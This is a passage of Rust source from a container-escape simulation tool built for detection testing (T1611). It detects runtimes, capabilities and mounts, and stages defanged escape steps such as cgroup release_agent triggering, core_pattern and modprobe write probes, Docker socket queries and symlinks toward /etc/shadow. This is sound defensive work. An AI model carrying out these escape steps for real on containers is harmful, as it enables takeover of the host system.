// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

// SIGNALBENCH - Container Escape Techniques (T1611)
// Implements MITRE ATT&CK T1611: Escape to Host
//
// These techniques detect and simulate container escape vectors based on:
// - Unit42 research on container breakouts
// - deepce enumeration capabilities
// - MITRE ATT&CK framework specifications
//
// Developed by Simon Sigre (simon@gocortex.io)
// Part of the GoCortex.io platform for security testing and validation

use crate::config::TechniqueConfig;
use crate::techniques::{
    AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, SimulationResult, Technique, TechniqueParameter,
};
use async_trait::async_trait;
use log::{debug, info, warn};
use crate::utils::bounded::Command;
use crate::safety::workdir::trusted_owner;
use crate::utils::run_files::{
    head, list_change, marker_script, private_file, private_run_dir, remove_artifacts, trusted_dir,
    trusted_program, write_private,
};
use crate::utils::shell_line;
use std::fs::{self, File};
use std::io::{BufRead, BufReader, Write};
use std::path::Path;
use std::time::Duration;

// =============================================================================
// SHARED UTILITIES - Container Detection and Enumeration
// =============================================================================

/// Container runtime detection result
#[derive(Debug, Clone)]
pub struct ContainerEnvironment {
    pub is_container: bool,
    pub runtime: Option<String>,
    pub container_id: Option<String>,
    pub hostname: Option<String>,
}

/// Linux capability information
#[derive(Debug, Clone, Default)]
pub struct CapabilityInfo {
    pub cap_effective: u64,
    pub cap_permitted: u64,
    pub cap_inheritable: u64,
    pub cap_bounding: u64,
    pub cap_ambient: u64,
}

/// Known Linux capabilities with their bit positions
pub const CAP_SYS_ADMIN: u64 = 1 << 21;
pub const CAP_SYS_PTRACE: u64 = 1 << 19;
pub const CAP_SYS_MODULE: u64 = 1 << 16;
pub const CAP_NET_ADMIN: u64 = 1 << 12;
pub const CAP_DAC_OVERRIDE: u64 = 1 << 1;
pub const CAP_DAC_READ_SEARCH: u64 = 1 << 2;
pub const CAP_SYS_RAWIO: u64 = 1 << 17;
pub const CAP_MKNOD: u64 = 1 << 27;

/// Detects if running inside a container and identifies the runtime
/// The prefix parameter allows callers to specify their technique-specific logging prefix
pub fn detect_container_environment_with_prefix(prefix: &str) -> ContainerEnvironment {
    debug!("[{}] Starting container environment detection", prefix);

    let mut env = ContainerEnvironment {
        is_container: false,
        runtime: None,
        container_id: None,
        hostname: None,
    };

    // Check for /.dockerenv file (Docker-specific)
    if Path::new("/.dockerenv").exists() {
        debug!("[{}] Found /.dockerenv - Docker container detected", prefix);
        env.is_container = true;
        env.runtime = Some("docker".to_string());
    }

    // Check cgroup for container indicators
    if let Ok(cgroup_content) = fs::read_to_string("/proc/1/cgroup") {
        debug!(
            "[{}] Analysing /proc/1/cgroup for container signatures",
            prefix
        );

        if cgroup_content.contains("/docker/") {
            debug!("[{}] Found /docker/ in cgroup - Docker detected", prefix);
            env.is_container = true;
            env.runtime = Some("docker".to_string());

            // Extract container ID from cgroup path
            for line in cgroup_content.lines() {
                if let Some(docker_pos) = line.find("/docker/") {
                    let id_start = docker_pos + 8;
                    if line.len() > id_start {
                        let container_id: String = line[id_start..].chars().take(12).collect();
                        if !container_id.is_empty() {
                            debug!("[{}] Extracted container ID: {}", prefix, container_id);
                            env.container_id = Some(container_id);
                        }
                    }
                    break;
                }
            }
        } else if cgroup_content.contains("/kubepods/")
            || cgroup_content.contains("/kubepods.slice/")
        {
            debug!(
                "[{}] Found kubepods in cgroup - Kubernetes container detected",
                prefix
            );
            env.is_container = true;
            env.runtime = Some("kubernetes".to_string());
        } else if cgroup_content.contains("/lxc/") {
            debug!(
                "[{}] Found /lxc/ in cgroup - LXC container detected",
                prefix
            );
            env.is_container = true;
            env.runtime = Some("lxc".to_string());
        } else if cgroup_content.contains("/containerd/") {
            debug!(
                "[{}] Found /containerd/ in cgroup - containerd detected",
                prefix
            );
            env.is_container = true;
            env.runtime = Some("containerd".to_string());
        } else if cgroup_content.contains("/podman/") {
            debug!("[{}] Found /podman/ in cgroup - Podman detected", prefix);
            env.is_container = true;
            env.runtime = Some("podman".to_string());
        }
    }

    // Check for container-specific environment variables
    if std::env::var("KUBERNETES_SERVICE_HOST").is_ok() {
        debug!(
            "[{}] Found KUBERNETES_SERVICE_HOST - Kubernetes environment",
            prefix
        );
        env.is_container = true;
        if env.runtime.is_none() {
            env.runtime = Some("kubernetes".to_string());
        }
    }

    // cgroup v2 + private cgroupns containers (Podman, LXC/Incus, nspawn)
    if !env.is_container {
        let pid1_environ = fs::read("/proc/1/environ").unwrap_or_default();
        let root_fstype = fs::read_to_string("/proc/self/mountinfo")
            .ok()
            .and_then(|m| root_fstype_from_mountinfo(&m));
        let pid1_cgroup = fs::read_to_string("/proc/1/cgroup").unwrap_or_default();
        let detect_virt = crate::utils::subprocess::StdCommand::new("systemd-detect-virt")
            .arg("--container")
            .stdin(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .output()
            .ok()
            .filter(|o| o.status.success())
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string());
        if let Some(runtime) = classify_container_signals(
            Path::new("/run/.containerenv").exists(),
            &pid1_environ,
            root_fstype.as_deref(),
            &pid1_cgroup,
            detect_virt.as_deref(),
        ) {
            debug!("[{}] Container signals say: {}", prefix, runtime);
            env.is_container = true;
            env.runtime = Some(runtime);
        }
    }

    // Get hostname
    if let Ok(hostname) = fs::read_to_string("/etc/hostname") {
        env.hostname = Some(hostname.trim().to_string());
        debug!("[{}] Hostname: {}", prefix, hostname.trim());
    }

    debug!(
        "[{}] Detection complete - is_container: {}, runtime: {:?}",
        prefix, env.is_container, env.runtime
    );

    env
}

/// Classify container signals (val110 PKC-15).  /.dockerenv, cgroup-v1 style
/// paths in /proc/1/cgroup and KUBERNETES_SERVICE_HOST miss every container
/// on cgroup v2 with a private cgroup namespace (Podman, LXC/Incus,
/// systemd-nspawn, plain containerd), where /proc/1/cgroup reads "0::/".
/// Those set /run/.containerenv (Podman) or container=<name> in PID 1's
/// environment (LXC, Incus, nspawn, Podman), or run from an overlay root.
/// Returns the runtime name when the signals say "container".
pub fn classify_container_signals(
    containerenv_exists: bool,
    pid1_environ: &[u8],
    root_fstype: Option<&str>,
    pid1_cgroup: &str,
    detect_virt_container: Option<&str>,
) -> Option<String> {
    if containerenv_exists {
        return Some("podman".to_string());
    }
    for var in pid1_environ.split(|b| *b == 0) {
        if let Some(v) = var.strip_prefix(b"container=") {
            let v = String::from_utf8_lossy(v).trim().to_string();
            if !v.is_empty() {
                return Some(v);
            }
        }
    }
    if let Some(v) = detect_virt_container {
        let v = v.trim();
        if !v.is_empty() && v != "none" {
            return Some(v.to_string());
        }
    }
    // An overlay/aufs root alone is also what some immutable hosts boot
    // from; count it only with PID 1 at the root of its cgroup namespace,
    // which a systemd host never shows (its PID 1 sits in /init.scope).
    if matches!(root_fstype, Some("overlay") | Some("aufs")) && pid1_cgroup.trim() == "0::/" {
        return Some("overlay-root".to_string());
    }
    None
}

/// Filesystem type of "/" in a /proc/self/mountinfo text.
pub fn root_fstype_from_mountinfo(mountinfo: &str) -> Option<String> {
    // The last "/" mount listed is the one in effect (over-mounts come later).
    mountinfo
        .lines()
        .filter(|l| l.split(' ').nth(4) == Some("/"))
        .filter_map(|l| l.split(" - ").nth(1))
        .filter_map(|rest| rest.split(' ').next())
        .next_back()
        .map(|s| s.to_string())
}

/// Create this run's private output directory (val110 PKC-01): the fixed
/// /tmp defaults were reused if they already existed, whoever owned them,
/// and the payloads written there were then run as root.
fn private_output_dir(tag: &str, base: &str) -> Result<String, String> {
    let dir = private_run_dir(base).map_err(|e| format!("{tag} {e}"))?;
    debug!("{tag} Private output directory: {dir}");
    Ok(dir)
}

/// The two directories of a RunC escape; the first does not stay when the
/// second cannot be made.
fn private_output_dirs(tag: &str, output: &str, symlinks: &str) -> Result<(String, String), String> {
    let output = private_output_dir(tag, output)?;
    match private_output_dir(tag, symlinks) {
        Ok(symlinks) => Ok((output, symlinks)),
        Err(e) => {
            let _ = remove_artifacts(&[output]);
            Err(e)
        }
    }
}

/// How long a docker command that may pull an image or start a container
/// gets.
pub const DOCKER_LIMIT: Duration = Duration::from_secs(90);

/// Whether the daemon has `image` already; None when docker cannot say.  An
/// image a run had to pull is cleanup's to remove (`remove_pulled_image`).
pub async fn docker_image_present(image: &str) -> Option<bool> {
    let output = Command::new("docker").args(["images", "-q", image]).output().await.ok()?;
    output.status.success().then(|| !output.stdout.trim_ascii().is_empty())
}

/// `docker <args>`; `docker` is the program (tests use a stand-in).
fn docker_command(docker: &[&str], args: &[&str]) -> Command {
    let mut c = Command::new(docker[0]);
    c.args(&docker[1..]).args(args).limit(DOCKER_LIMIT);
    c
}

/// The ID `image` names (None: docker cannot say, or there is none).
async fn docker_image_id(docker: &[&str], image: &str) -> Option<String> {
    let args = ["images", "-q", "--no-trunc", image];
    let output = docker_command(docker, &args).output().await.ok()?;
    let id = String::from_utf8_lossy(&output.stdout).lines().next().unwrap_or("").trim().to_string();
    (output.status.success() && !id.is_empty()).then_some(id)
}

/// Point `image` at `before` again, the ID it had until the run pulled a
/// newer one under that name, and remove the newer one unless it has a name
/// of its own.
async fn restore_image_tag(docker: &[&str], image: &str, before: &str) -> Result<(), String> {
    let Some(now) = docker_image_id(docker, image).await.filter(|now| now != before) else {
        return Ok(()); // the pull brought nothing new
    };
    let _ = docker_command(docker, &["tag", before, image]).output().await;
    let after = docker_image_id(docker, image).await;
    if after.as_deref() != Some(before) {
        return Err(format!("{image} was {before} before the run's docker pull and is {after:?} now"));
    }
    info!("{image} is {before} again, as before the run's docker pull");
    let names = ["image", "inspect", "--format", "{{len .RepoTags}}", &now];
    let names = docker_command(docker, &names).output().await;
    if !names.is_ok_and(|o| String::from_utf8_lossy(&o.stdout).trim() == "0") {
        return Ok(()); // it had another name before: not the run's to remove
    }
    match docker_command(docker, &["rmi", &now]).output().await {
        Ok(o) if o.status.success() => Ok(()),
        Ok(o) => Err(format!(
            "image {now}, pulled by the run, not removed: {}",
            String::from_utf8_lossy(&o.stderr).trim()
        )),
        Err(e) => Err(format!("image {now}, pulled by the run, not removed: {e}")),
    }
}

/// Remove an image this run pulled.
pub async fn remove_pulled_image(image: &str) -> Result<(), String> {
    if docker_image_present(image).await != Some(true) {
        return Ok(());
    }
    match Command::new("docker").args(["rmi", image]).limit(DOCKER_LIMIT).output().await {
        Ok(o) if o.status.success() => {
            info!("Removed the image the run pulled: {image}");
            Ok(())
        }
        Ok(o) => Err(format!(
            "image {image}, pulled by the run, not removed: {}",
            String::from_utf8_lossy(&o.stderr).trim()
        )),
        Err(e) => Err(format!("image {image}, pulled by the run, not removed: {e}")),
    }
}

/// A plain file the caller made: not a link, not another user's.
fn is_own_file(path: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    fs::symlink_metadata(path)
        .is_ok_and(|m| m.is_file() && m.uid() == unsafe { libc::geteuid() })
}

/// PATH for a command that runs in another root (chroot, nsenter into PID
/// 1's mount namespace, a container's chroot into /host).  The one
/// signalbench has was checked against its own root (`safety::process`):
/// there /usr/local/bin may be a group's to write to, and a `cat` in it
/// would be run as root.  These four are root's in every root `trusted_root`
/// accepts.
const OTHER_ROOT_PATH: &str = "/usr/sbin:/usr/bin:/sbin:/bin";

/// Whether `program` runs its command in another root.
fn enters_another_root(program: &str) -> bool {
    matches!(program, "chroot" | "nsenter")
}

/// Remove a marker made through `how` (nsenter into the host, a chroot)
/// where this process may not see it; where it can, a plain removal is the
/// fallback.  Err when neither worked.
async fn remove_host_marker(tag: &str, how: &[&str], path: &str) -> Result<(), String> {
    let mut command = Command::new(how[0]);
    if enters_another_root(how[0]) {
        command.env("PATH", OTHER_ROOT_PATH);
    }
    let result = command.args(&how[1..]).args(["rm", "-f", path]).output().await;
    if matches!(&result, Ok(o) if o.status.success()) {
        info!("{tag} Removed host marker file: {path}");
        return Ok(());
    }
    if is_own_file(path) {
        return remove_artifacts(&[path]);
    }
    let why = match result {
        Ok(o) => String::from_utf8_lossy(&o.stderr).trim().to_string(),
        Err(e) => e.to_string(),
    };
    Err(format!("host marker {path} not removed: {why}"))
}

/// `touch <path>`, to show that a directory can be written to, leaving
/// nothing.  The file is made first, new and ours: touch follows a link that
/// is there -- a planted one would have root create or stamp any file.  In a
/// directory that is not root's alone (/var/log is the group syslog's on
/// Ubuntu, and not sticky) it can still be swapped for a link before touch
/// opens it: -h stamps the link itself, -c creates nothing.
/// Returns the finding and whether it worked.
async fn touch_test(path: &str) -> (bool, String) {
    let made = private_file(path).map(|_| ());
    if let Err(e) = &made {
        // Not writable for us: touch only says so.  Anything else means
        // something is there already.
        let blocked = e.kind() == std::io::ErrorKind::PermissionDenied
            || e.raw_os_error() == Some(libc::EROFS);
        if !blocked {
            return (false, format!("[EXEC] touch {path} - not run: {e}"));
        }
    }
    // (without -c where nothing was made: a missing file is then an error)
    let flags: &[&str] = if made.is_ok() { &["-h", "-c"] } else { &["-h"] };
    let touched = Command::new("touch").args(flags).arg(path).output().await;
    if made.is_ok() {
        let _ = Command::new("rm").args(["-f", path]).output().await;
        let _ = fs::remove_file(path);
    }
    match touched {
        Ok(o) if o.status.success() && made.is_ok() => {
            (true, format!("[CRITICAL] touch {path} - SUCCESS (writable!)"))
        }
        Ok(_) => (false, format!("[EXEC] touch {path} - BLOCKED")),
        Err(e) => (false, format!("[EXEC] touch {path} - ERROR: {e}")),
    }
}

/// `ln -s <target> <link>` issued where it cannot take effect: the name is
/// taken by an empty file of this run's, so ln's symlink(2) fails.  A real
/// link in /var/log to / or /etc/shadow was followed by whatever reads that
/// directory as root -- kubelet's /logs, a log shipper -- and carried off
/// the host for as long as it was there.  -T: a directory another user puts
/// in place of the file is a taken name too, where ln would make the link
/// inside it and leave it there.  (Whoever may change /var/log can take the
/// name away, and could make the same link without us; one ln makes then is
/// removed at once.)
async fn attempt_symlink(target: &str, link: &str) -> String {
    if let Err(e) = private_file(link) {
        return format!("[EXEC] ln -s {target} {link} - not run: {e}");
    }
    let result = Command::new("ln").args(["-s", "-T", target, link]).output().await;
    let made = fs::symlink_metadata(link).is_ok_and(|m| m.file_type().is_symlink());
    let removed = fs::remove_file(link);
    match (result, made, removed) {
        (_, _, Err(e)) => format!("[WARNING] {link} could not be removed: {e}"),
        (Err(e), ..) => format!("[EXEC] ln -s {target} {link} - ERROR: {e}"),
        (_, true, _) => format!("[WARNING] ln -s {target} {link} made a link after all; removed at once"),
        _ => format!("[ATTEMPT] ln -s {target} {link} - issued, refused by design (the name was taken): no link made"),
    }
}

/// Root may run programs out of `root` (chroot): everything a shell and its
/// libraries are loaded from there is root's alone.  /host is the host's /
/// in a container; on a host it can be any directory of that name.
fn trusted_root(root: &str) -> Result<(), String> {
    use std::os::unix::fs::MetadataExt;
    trusted_dir(Path::new(root))?;
    for part in ["bin", "sbin", "lib", "lib64", "usr", "usr/bin", "usr/sbin", "usr/lib", "usr/lib64", "etc"] {
        let path = Path::new(root).join(part);
        match fs::symlink_metadata(&path) {
            Ok(m) if !trusted_owner(m.uid()) || (!m.file_type().is_symlink() && m.mode() & 0o022 != 0) => {
                return Err(format!("{} can be changed by another user", path.display()));
            }
            Err(e) if e.kind() != std::io::ErrorKind::NotFound => {
                return Err(format!("{}: {e}", path.display()));
            }
            _ => {}
        }
    }
    Ok(())
}

/// Whether `path` names the very same file from the root directory `root`.
fn same_file_from(root: &Path, path: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    let there = fs::symlink_metadata(root.join(path.trim_start_matches('/')));
    let here = fs::symlink_metadata(path);
    matches!((here, there), (Ok(a), Ok(b)) if a.dev() == b.dev() && a.ino() == b.ino())
}

/// Whether `payload` means the same to the kernel, which starts a
/// release_agent in the host's own namespaces and root, as to this process.
/// A chroot shares the namespaces but not the root: what /tmp/x is in here,
/// any user of the host's /tmp could have made out there.
fn kernel_runs_ours(is_container: bool, payload: &str) -> bool {
    let ns = |p: &str| fs::read_link(p).ok();
    !is_container
        && same_file_from(Path::new("/proc/1/root"), payload)
        && ns("/proc/self/ns/pid").is_some_and(|l| l == Path::new("pid:[4026531836]"))
        && ns("/proc/self/ns/mnt").is_some()
        && ns("/proc/self/ns/mnt") == ns("/proc/1/ns/mnt")
}

/// The release_agent T1611-CGROUP sets.  In a container or a chroot the kernel looks the
/// path up on the host, where the run's private directory does not exist and
/// any local user could make it in time: root's payload would be theirs.
/// There it is a name in the host's /, where only root can make files (and
/// nothing is): the write and the trigger happen, nothing runs.
fn release_agent_target(on_host: bool, payload: &str) -> &str {
    if on_host {
        payload
    } else {
        "/signalbench_cgroup_escape_payload.sh"
    }
}

/// `echo <value> > <path>` for bash -c, both quoted: output_dir may hold a
/// space or a `;`.
fn echo_line(value: &str, path: &str) -> String {
    format!("{} > {}", shell_line(&["echo", value]), shell_line(&[path]))
}

/// The line that puts a short-lived sh into the cgroup whose cgroup.procs is
/// `procs`: its end triggers release_agent.
fn trigger_line(procs: &str) -> String {
    let inner = format!("echo $$ > {} && exit 0", shell_line(&[procs]));
    format!("{} 2>/dev/null || true", shell_line(&["sh", "-c", &inner]))
}

/// The pipe that asks the Docker daemon at `socket` for its version through
/// socat, or None for a path that would be more than a path in an address
/// of socat's (a `,` starts options, `!!` a second address: `!!EXEC:...` runs
/// a program).
fn socat_line(socket: &str) -> Option<String> {
    let plain = !socket.is_empty()
        && socket.chars().all(|c| c.is_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | '+' | '@' | ' '));
    plain.then(|| {
        format!(
            "echo -e 'GET /version HTTP/1.0\\r\\n\\r\\n' | {} 2>/dev/null | head -20",
            shell_line(&["socat", "-", &format!("UNIX-CONNECT:{socket}")])
        )
    })
}

/// Set a v1 hierarchy's release_agent back to what it was, and check it.
/// Where the host has the hierarchy mounted it is the host's own setting: it
/// used to be cleared, whatever it had held.
fn restore_release_agent(path: &str, before: &str) -> Result<(), String> {
    let name = before.trim_end_matches('\n');
    fs::write(path, format!("{name}\n")).map_err(|e| format!("release_agent not restored to '{name}': {e}"))?;
    match fs::read_to_string(path) {
        Ok(now) if now.trim_end_matches('\n') == name => Ok(()),
        now => Err(format!("release_agent not restored to '{name}': it is {now:?}")),
    }
}

/// Whether the caller may write to `path` as things are: access(2) says no
/// where the mode bits say yes on a read-only mount, as /proc/sys is in an
/// ordinary container, and writes nothing.
fn can_write(path: &str) -> bool {
    std::ffi::CString::new(path)
        // SAFETY: a NUL-terminated string, only read.
        .is_ok_and(|p| unsafe { libc::access(p.as_ptr(), libc::W_OK) } == 0)
}

/// The kernel settings T1611.012 and .014 aim at.
const KERNEL_SETTINGS: &[&str] = &[
    "/proc/sys/kernel/core_pattern",
    "/proc/sys/kernel/modprobe",
    "/proc/sys/kernel/panic",
    "/proc/sys/kernel/hostname",
];

fn kernel_settings() -> Vec<Option<String>> {
    KERNEL_SETTINGS.iter().map(|p| fs::read_to_string(p).ok()).collect()
}

/// The finding that says the settings are what they were.
fn settings_finding(before: &[Option<String>]) -> String {
    let after = kernel_settings();
    let changed: Vec<&str> = KERNEL_SETTINGS
        .iter()
        .zip(before.iter().zip(&after))
        .filter(|(_, (b, a))| b != a)
        .map(|(p, _)| *p)
        .collect();
    if changed.is_empty() {
        "[SAFE] Verified: core_pattern, modprobe, panic and hostname are what they were before the run".to_string()
    } else {
        format!("[WARNING] Changed while the run lasted, not by it: {}", changed.join(", "))
    }
}

/// The shell line that writes `value` to a kernel setting, with one more
/// redirection: the setting is opened for writing -- the event a sensor
/// sees, and the proof that it can be written -- and `value` goes to
/// /dev/null.  Written for real, core_pattern and modprobe named programs in
/// /tmp for the kernel to run as root, for any local user to supply; and a
/// container that can write them does it to its host.
pub fn harmless_setting_write(value: &str, setting: &str) -> String {
    format!("echo '{value}' > {setting} > /dev/null")
}

/// The verdict of a RunC escape: the findings tagged [OK] are the ones that
/// show a protection failing -- a kernel setting opened for writing, a bind
/// over one or over the console.  What the run did to get there is [EXEC].
fn runc_verdict(cve: &str, is_container: bool, findings: &[String], protected: &str) -> String {
    let message = match findings.iter().filter(|f| f.starts_with("[OK]")).count() {
        0 => format!("{cve}: {protected} appear protected"),
        n => format!("{cve}: {n} protection(s) did not hold - potential escape vectors found"),
    };
    host_qualified_verdict(is_container, message)
}

/// Run `harmless_setting_write` and say what it showed.
async fn attempt_setting_write(tag: &str, value: &str, setting: &str) -> String {
    let name = setting.rsplit('/').next().unwrap_or(setting);
    info!("{tag} Attempting write to {setting} (opened for writing; nothing is written)");
    match Command::new("sh").args(["-c", &harmless_setting_write(value, setting)]).output().await {
        Ok(output) if output.status.success() => {
            info!("{tag} [OK] {name} is writable");
            format!("[OK] {name} opened for writing - escape possible! ('{value}' was not written)")
        }
        Ok(output) => format!(
            "[INFO] Write to {name} blocked: {}",
            String::from_utf8_lossy(&output.stderr).trim()
        ),
        Err(e) => format!("[ERROR] {name} write attempt error: {e}"),
    }
}

/// unshare's options for `mount_in_own_namespace`.  Private is its default
/// only since util-linux 2.27: before, the new namespace shares systemd's
/// mounts, and one made in it appears on the host and stays.  An unshare that
/// does not know the option runs nothing.
const OWN_MOUNTS: [&str; 3] = ["--mount", "--propagation", "private"];

/// `mount <args>` in a mount namespace made for it: a mount over
/// /proc/sys/kernel/core_pattern or a changed propagation of / is really
/// made, seen by nothing else, and gone when mount exits.  Without
/// CAP_SYS_ADMIN neither unshare nor mount can do anything: mount is then
/// run directly, and refused.
async fn mount_in_own_namespace(caps: &CapabilityInfo, args: &[&str]) -> std::io::Result<std::process::Output> {
    if has_capability(caps, CAP_SYS_ADMIN) {
        Command::new("unshare").args(OWN_MOUNTS).arg("mount").args(args).output().await
    } else {
        Command::new("mount").args(args).output().await
    }
}

/// The cgroup v1 hierarchy id a controller is bound to, from /proc/cgroups
/// ("#subsys_name hierarchy num_cgroups enabled"); 0 means cgroup v2/unbound.
pub fn cgroup_v1_hierarchy(proc_cgroups: &str, controller: &str) -> Option<u32> {
    proc_cgroups
        .lines()
        .filter(|l| !l.starts_with('#'))
        .map(|l| l.split_whitespace().collect::<Vec<_>>())
        .find(|f| f.first() == Some(&controller))
        .and_then(|f| f.get(1).and_then(|h| h.parse().ok()))
}

/// The number of cgroups in `controller`'s hierarchy, from /proc/cgroups.
pub fn cgroup_v1_num_cgroups(proc_cgroups: &str, controller: &str) -> Option<u32> {
    proc_cgroups
        .lines()
        .filter(|l| !l.starts_with('#'))
        .map(|l| l.split_whitespace().collect::<Vec<_>>())
        .find(|f| f.first() == Some(&controller))
        .and_then(|f| f.get(2).and_then(|n| n.parse().ok()))
}

/// Wait (up to 3 s) until `controller`'s hierarchy holds only its root
/// cgroup.  A removed child is freed asynchronously, and the kernel only
/// destroys a v1 hierarchy at umount if the root has no children left then
/// (lab: unmounting straight after rmdir left rdma on hierarchy 1, holding
/// just its root, until reboot).
async fn wait_for_cgroup_v1_root_only(controller: &str) -> bool {
    for _ in 0..30 {
        let n = fs::read_to_string("/proc/cgroups")
            .ok()
            .and_then(|c| cgroup_v1_num_cgroups(&c, controller));
        if n.is_none_or(|n| n <= 1) {
            return true;
        }
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
    false
}

/// Wait (up to 3 s: the kernel frees an emptied v1 root asynchronously) for
/// `controller` to be back on hierarchy `expected`.
async fn wait_for_cgroup_v1_hierarchy(controller: &str, expected: u32) -> Result<(), String> {
    let mut last = None;
    for _ in 0..30 {
        last = fs::read_to_string("/proc/cgroups")
            .ok()
            .and_then(|c| cgroup_v1_hierarchy(&c, controller));
        if last.is_none() || last == Some(expected) {
            return Ok(());
        }
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
    Err(format!(
        "{controller} cgroup v1 hierarchy still active (hierarchy {:?}, expected {expected}); it stays until reboot",
        last
    ))
}

/// On a host that is not a container an escape verdict means nothing
/// (val110 PKC-16): say so, and keep the in-container verdict for reference.
/// The checks and their telemetry run the same either way.
pub fn host_qualified_verdict(is_container: bool, message: String) -> String {
    if is_container {
        message
    } else {
        format!(
            "Host, not a container: escape verdict not applicable (the checks ran and generated their telemetry; in a container the verdict would read: {message})"
        )
    }
}

/// Unmount `path`, falling back to a lazy detach, and say whether anything
/// is still mounted there (val110 PKC-07: the result used to be ignored).
async fn unmount_checked(tag: &str, path: &str) -> Result<(), String> {
    let _ = Command::new("umount").args([path]).output().await;
    if crate::safety::workdir::current_mounts_at_or_below(Path::new(path))
        .map(|m| m.is_empty())
        .unwrap_or(false)
    {
        return Ok(());
    }
    warn!("{tag} umount {path} failed; detaching lazily");
    crate::safety::workdir::detach_mounts_below(Path::new(path))
}

/// Parses Linux capabilities from /proc/self/status
/// The prefix parameter allows callers to specify their technique-specific logging prefix
pub fn parse_capabilities_with_prefix(prefix: &str) -> CapabilityInfo {
    debug!("[{}] Parsing capabilities from /proc/self/status", prefix);

    let mut caps = CapabilityInfo::default();

    if let Ok(file) = File::open("/proc/self/status") {
        let reader = BufReader::new(file);

        for line in reader.lines().map_while(Result::ok) {
            if let Some((key, value)) = line.split_once(':') {
                let value = value.trim();
                match key {
                    "CapEff" => {
                        if let Ok(v) = u64::from_str_radix(value, 16) {
                            caps.cap_effective = v;
                            debug!("[{}] CapEff: 0x{:016x}", prefix, v);
                        }
                    }
                    "CapPrm" => {
                        if let Ok(v) = u64::from_str_radix(value, 16) {
                            caps.cap_permitted = v;
                            debug!("[{}] CapPrm: 0x{:016x}", prefix, v);
                        }
                    }
                    "CapInh" => {
                        if let Ok(v) = u64::from_str_radix(value, 16) {
                            caps.cap_inheritable = v;
                            debug!("[{}] CapInh: 0x{:016x}", prefix, v);
                        }
                    }
                    "CapBnd" => {
                        if let Ok(v) = u64::from_str_radix(value, 16) {
                            caps.cap_bounding = v;
                            debug!("[{}] CapBnd: 0x{:016x}", prefix, v);
                        }
                    }
                    "CapAmb" => {
                        if let Ok(v) = u64::from_str_radix(value, 16) {
                            caps.cap_ambient = v;
                            debug!("[{}] CapAmb: 0x{:016x}", prefix, v);
                        }
                    }
                    _ => {}
                }
            }
        }
    } else {
        debug!("[{}] Failed to open /proc/self/status", prefix);
    }

    caps
}

/// Checks if a specific capability is set in effective capabilities
pub fn has_capability(caps: &CapabilityInfo, cap_bit: u64) -> bool {
    (caps.cap_effective & cap_bit) != 0
}

/// Mount point information
#[derive(Debug, Clone)]
pub struct MountInfo {
    pub source: String,
    pub target: String,
    pub fstype: String,
    pub options: String,
}

/// Enumerates mount points from /proc/self/mounts
/// The prefix parameter allows callers to specify their technique-specific logging prefix
pub fn enumerate_mounts_with_prefix(prefix: &str) -> Vec<MountInfo> {
    debug!(
        "[{}] Enumerating mount points from /proc/self/mounts",
        prefix
    );

    let mut mounts = Vec::new();

    if let Ok(content) = fs::read_to_string("/proc/self/mounts") {
        for line in content.lines() {
            let parts: Vec<&str> = line.split_whitespace().collect();
            if parts.len() >= 4 {
                let mount = MountInfo {
                    source: parts[0].to_string(),
                    target: parts[1].to_string(),
                    fstype: parts[2].to_string(),
                    options: parts[3].to_string(),
                };
                debug!(
                    "[{}] Found: {} -> {} ({})",
                    prefix, mount.source, mount.target, mount.fstype
                );
                mounts.push(mount);
            }
        }
    }

    debug!("[{}] Enumerated {} mount points", prefix, mounts.len());
    mounts
}

/// Checks if a path appears to be a host mount (not container-internal)
pub fn is_sensitive_mount(mount: &MountInfo) -> bool {
    let sensitive_targets = [
        "/etc",
        "/var/run",
        "/var/log",
        "/root",
        "/home",
        "/proc/sys",
        "/sys",
        "/dev",
        "/",
    ];

    let sensitive_sources = [
        "/dev/sda",
        "/dev/xvda",
        "/dev/nvme",
        "/dev/vda",
        "overlay",
        "aufs",
    ];

    // Check if mounting sensitive host paths
    for target in &sensitive_targets {
        if mount.target == *target || mount.target.starts_with(&format!("{}/", target)) {
            return true;
        }
    }

    // Check for block device mounts
    for source in &sensitive_sources {
        if mount.source.starts_with(source) {
            return true;
        }
    }

    false
}

/// Checks for Docker socket access
/// The prefix parameter allows callers to specify their technique-specific logging prefix
pub fn check_docker_socket_with_prefix(prefix: &str) -> Option<String> {
    debug!("[{}] Checking for Docker socket access", prefix);

    let socket_paths = [
        "/var/run/docker.sock",
        "/run/docker.sock",
        "/var/run/podman/podman.sock",
        "/run/podman/podman.sock",
    ];

    for path in &socket_paths {
        if Path::new(path).exists() {
            debug!("[{}] Found container runtime socket: {}", prefix, path);
            return Some(path.to_string());
        }
    }

    debug!("[{}] No container runtime socket found", prefix);
    None
}

/// Gets the container's gateway IP (potential host IP)
/// The prefix parameter allows callers to specify their technique-specific logging prefix
pub fn get_gateway_ip_with_prefix(prefix: &str) -> Option<String> {
    debug!("[{}] Attempting to determine gateway IP", prefix);

    if let Ok(content) = fs::read_to_string("/proc/net/route") {
        for line in content.lines().skip(1) {
            let parts: Vec<&str> = line.split_whitespace().collect();
            if parts.len() >= 3 && parts[1] == "00000000" {
                // Gateway is in parts[2], hex-encoded in reverse byte order
                let hex_ip = parts[2];
                if hex_ip.len() == 8 {
                    if let Ok(ip_num) = u32::from_str_radix(hex_ip, 16) {
                        let ip = format!(
                            "{}.{}.{}.{}",
                            ip_num & 0xFF,
                            (ip_num >> 8) & 0xFF,
                            (ip_num >> 16) & 0xFF,
                            (ip_num >> 24) & 0xFF
                        );
                        debug!("[{}] Gateway IP: {}", prefix, ip);
                        return Some(ip);
                    }
                }
            }
        }
    }

    debug!("[{}] Could not determine gateway IP", prefix);
    None
}

// =============================================================================
// SHARED VERIFICATION HELPERS
// Used by T1611-SOCK / MOUNT / CGROUP / PRIV / PIDNS to exercise post-escape
// host access and emit consistent [VERIFIED] / [UNVERIFIED] log markers that
// EDR/XDR detection chains can grep for.
// =============================================================================

/// Structured outcome of a verification step.
#[derive(Debug, Clone)]
pub struct VerificationResult {
    pub verified: bool,
    pub evidence: String,
}

/// Emit a consistent verification log line for a technique. With `escaped`
/// -- what a success shows, and only where it is an escape: on a host that
